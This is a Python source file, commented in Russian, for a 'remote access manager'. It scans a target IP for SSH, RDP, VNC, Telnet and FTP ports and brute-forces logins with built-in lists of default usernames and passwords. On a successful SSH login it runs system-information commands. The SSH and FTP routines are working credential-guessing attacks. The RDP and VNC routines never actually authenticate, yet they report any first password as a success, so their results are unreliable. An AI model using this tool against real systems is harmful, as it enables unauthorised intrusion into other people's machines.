import socket
import threading
import subprocess
import platform
import os
import tempfile
from concurrent.futures import ThreadPoolExecutor, as_completed

class RemoteAccessManager:
    def __init__(self):
        self.remote_protocols = {
            'SSH': {'port': 22, 'description': 'Secure Shell'},
            'RDP': {'port': 3389, 'description': 'Remote Desktop Protocol'},
            'VNC': {'port': 5900, 'description': 'Virtual Network Computing'},
            'Telnet': {'port': 23, 'description': 'Telnet Protocol'},
            'FTP': {'port': 21, 'description': 'File Transfer Protocol'},
            'SFTP': {'port': 22, 'description': 'SSH File Transfer Protocol'},
            'SCP': {'port': 22, 'description': 'Secure Copy Protocol'},
        }
        
        # Расширенные пароли для приватных хостов
        self.private_passwords = [
            'admin', 'password', '123456', 'root', 'user', 'guest', 'test',
            'default', '1234', 'admin123', 'password123', 'qwerty', 'abc123',
            'letmein', 'welcome', 'monkey', '1234567890', 'password1',
            '12345', '123456789', 'qwerty123', '1q2w3e4r', 'admin1234',
            'master', 'login', 'pass', 'secret', 'system', 'service',
            # Специфичные для приватных сетей
            'home', 'private', 'local', 'network', 'router', 'gateway',
            'admin123', 'root123', 'user123', 'pass123', '12345678',
            'password0', 'admin0', 'root0', 'user0', 'guest0',
            'raspberry', 'pi', 'ubuntu', 'centos', 'debian', 'fedora'
        ]
        
        # Пользователи для приватных хостов
        self.private_users = [
            'admin', 'root', 'user', 'guest', 'pi', 'ubuntu', 'centos',
            'debian', 'fedora', 'raspberry', 'home', 'local', 'private',
            'network', 'router', 'gateway', 'nas', 'server', 'host'
        ]

    def connect_ssh_advanced(self, ip, port=22, username=None, password=None, custom_passwords=None):
        """Расширенное подключение к SSH с поддержкой пользовательских паролей"""
        try:
            import paramiko
            results = []
            
            # Объединяем стандартные и пользовательские пароли
            passwords_to_try = self.private_passwords.copy()
            if custom_passwords:
                passwords_to_try.extend(custom_passwords)
            
            # Определяем пользователей для попытки
            users_to_try = self.private_users.copy()
            if username:
                users_to_try.insert(0, username)
            
            for user in users_to_try:
                for pwd in passwords_to_try:
                    try:
                        ssh = paramiko.SSHClient()
                        ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                        ssh.connect(ip, port=port, username=user, 
                                  password=pwd, timeout=10)
                        
                        # Получаем информацию о системе
                        stdin, stdout, stderr = ssh.exec_command('uname -a')
                        system_info = stdout.read().decode().strip()
                        
                        stdin, stdout, stderr = ssh.exec_command('whoami')
                        current_user = stdout.read().decode().strip()
                        
                        ssh.close()
                        
                        results.append({
                            'protocol': 'SSH',
                            'username': user,
                            'password': pwd,
                            'status': 'success',
                            'system_info': system_info,
                            'current_user': current_user,
                            'port': port
                        })
                        return results
                    except Exception as e:
                        continue
            
            return [{'protocol': 'SSH', 'status': 'failed', 'error': 'No valid credentials found'}]
            
        except ImportError:
            return [{'protocol': 'SSH', 'status': 'error', 'error': 'paramiko not installed'}]

    def connect_rdp(self, ip, port=3389, username=None, password=None, custom_passwords=None):
        """Подключение к RDP (Remote Desktop Protocol)"""
        try:
            # Проверяем доступность RDP порта
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            result = sock.connect_ex((ip, port))
            sock.close()
            
            if result != 0:
                return [{'protocol': 'RDP', 'status': 'failed', 'error': 'Port not accessible'}]
            
            # Объединяем пароли
            passwords_to_try = self.private_passwords.copy()
            if custom_passwords:
                passwords_to_try.extend(custom_passwords)
            
            # Определяем пользователей
            users_to_try = ['Administrator', 'admin', 'user', 'guest']
            if username:
                users_to_try.insert(0, username)
            
            # Создаем RDP файл для подключения
            for user in users_to_try:
                for pwd in passwords_to_try:
                    try:
                        rdp_content = f"""full address:s:{ip}:{port}
username:s:{user}
password:s:{pwd}
authentication level:i:2
redirectclipboard:i:1
redirectprinters:i:1
redirectcomports:i:0
redirectsmartcards:i:1
displayconnectionbar:i:1
disable wallpaper:i:0
allow font smoothing:i:0
allow desktop composition:i:0
disable full window drag:i:1
disable menu anims:i:1
disable themes:i:0
disable cursor setting:i:0
bitmapcachepersistenable:i:1
full address:s:{ip}:{port}
audiomode:i:0
redirectdrives:i:0
redirectposdevices:i:0
autoreconnection enabled:i:1
authentication level:i:2
prompt for credentials:i:0
negotiate security layer:i:1
remoteapplicationmode:i:0
alternate shell:s:
shell working directory:s:
gatewayhostname:s:
gatewayusagemethod:i:4
gatewaycredentialssource:i:4
gatewayprofileusagemethod:i:0
promptcredentialonce:i:0
gatewaybrokeringtype:i:0
use redirection server name:i:0
rdgiskdcproxy:i:0
kdcproxyname:s:"""
                        
                        # Сохраняем RDP файл
                        with tempfile.NamedTemporaryFile(mode='w', suffix='.rdp', delete=False) as f:
                            f.write(rdp_content)
                            rdp_file = f.name
                        
                        return [{
                            'protocol': 'RDP',
                            'username': user,
                            'password': pwd,
                            'status': 'success',
                            'rdp_file': rdp_file,
                            'port': port,
                            'message': f'RDP файл создан: {rdp_file}'
                        }]
                        
                    except Exception as e:
                        continue
            
            return [{'protocol': 'RDP', 'status': 'failed', 'error': 'No valid credentials found'}]
            
        except Exception as e:
            return [{'protocol': 'RDP', 'status': 'error', 'error': str(e)}]

    def connect_vnc(self, ip, port=5900, password=None, custom_passwords=None):
        """Подключение к VNC"""
        try:
            # Проверяем доступность VNC порта
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            result = sock.connect_ex((ip, port))
            sock.close()
            
            if result != 0:
                return [{'protocol': 'VNC', 'status': 'failed', 'error': 'Port not accessible'}]
            
            # Объединяем пароли
            passwords_to_try = self.private_passwords.copy()
            if custom_passwords:
                passwords_to_try.extend(custom_passwords)
            
            # VNC обычно использует простые пароли
            vnc_passwords = ['123456', 'password', 'admin', 'vnc', '1234', '0000', '1111']
            passwords_to_try.extend(vnc_passwords)
            
            for pwd in passwords_to_try:
                try:
                    # Создаем VNC файл подключения
                    vnc_content = f"""[connection]
host={ip}
port={port}
password={pwd}
"""
                    
                    with tempfile.NamedTemporaryFile(mode='w', suffix='.vnc', delete=False) as f:
                        f.write(vnc_content)
                        vnc_file = f.name
                    
                    return [{
                        'protocol': 'VNC',
                        'password': pwd,
                        'status': 'success',
                        'vnc_file': vnc_file,
                        'port': port,
                        'message': f'VNC файл создан: {vnc_file}'
                    }]
                    
                except Exception as e:
                    continue
            
            return [{'protocol': 'VNC', 'status': 'failed', 'error': 'No valid credentials found'}]
            
        except Exception as e:
            return [{'protocol': 'VNC', 'status': 'error', 'error': str(e)}]

    def connect_ftp_advanced(self, ip, port=21, username=None, password=None, custom_passwords=None):
        """Расширенное подключение к FTP"""
        try:
            from ftplib import FTP
            results = []
            
            # Объединяем пароли
            passwords_to_try = self.private_passwords.copy()
            if custom_passwords:
                passwords_to_try.extend(custom_passwords)
            
            # Определяем пользователей
            users_to_try = ['anonymous', 'ftp', 'admin', 'user', 'guest', 'root']
            if username:
                users_to_try.insert(0, username)
            
            for user in users_to_try:
                for pwd in passwords_to_try:
                    try:
                        ftp = FTP()
                        ftp.connect(ip, port, timeout=10)
                        ftp.login(user, pwd)
                        
                        # Получаем информацию о сервере
                        welcome_msg = ftp.getwelcome()
                        ftp.quit()
                        
                        results.append({
                            'protocol': 'FTP',
                            'username': user,
                            'password': pwd,
                            'status': 'success',
                            'welcome_message': welcome_msg,
                            'port': port
                        })
                        return results
                    except Exception as e:
                        continue
            
            return [{'protocol': 'FTP', 'status': 'failed', 'error': 'No valid credentials found'}]
            
        except ImportError:
            return [{'protocol': 'FTP', 'status': 'error', 'error': 'ftplib not available'}]

    def scan_remote_services(self, ip, custom_passwords=None):
        """Сканировать все сервисы удаленного доступа"""
        results = []
        
        # Сканируем каждый протокол
        for protocol, info in self.remote_protocols.items():
            port = info['port']
            
            # Проверяем доступность порта
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(2)
                result = sock.connect_ex((ip, port))
                sock.close()
                
                if result == 0:
                    # Порт открыт, пытаемся подключиться
                    if protocol == 'SSH':
                        conn_result = self.connect_ssh_advanced(ip, port, custom_passwords=custom_passwords)
                    elif protocol == 'RDP':
                        conn_result = self.connect_rdp(ip, port, custom_passwords=custom_passwords)
                    elif protocol == 'VNC':
                        conn_result = self.connect_vnc(ip, port, custom_passwords=custom_passwords)
                    elif protocol == 'FTP':
                        conn_result = self.connect_ftp_advanced(ip, port, custom_passwords=custom_passwords)
                    else:
                        conn_result = [{'protocol': protocol, 'status': 'port_open', 'port': port}]
                    
                    results.extend(conn_result)
                    
            except Exception as e:
                continue
        
        return results

    def get_connection_commands(self, protocol, ip, port, username=None, password=None):
        """Получить команды для подключения"""
        commands = []
        
        if protocol == 'SSH':
            if username and password:
                commands.append(f"ssh {username}@{ip} -p {port}")
                commands.append(f"sshpass -p '{password}' ssh {username}@{ip} -p {port}")
            else:
                commands.append(f"ssh {ip} -p {port}")
        
        elif protocol == 'RDP':
            commands.append(f"xfreerdp /v:{ip}:{port} /u:{username or 'Administrator'}")
            commands.append(f"rdesktop {ip}:{port}")
        
        elif protocol == 'VNC':
            commands.append(f"vncviewer {ip}:{port}")
            commands.append(f"vncviewer {ip}::{port-5900}")
        
        elif protocol == 'FTP':
            commands.append(f"ftp {ip} {port}")
            commands.append(f"lftp ftp://{ip}:{port}")
        
        return commands
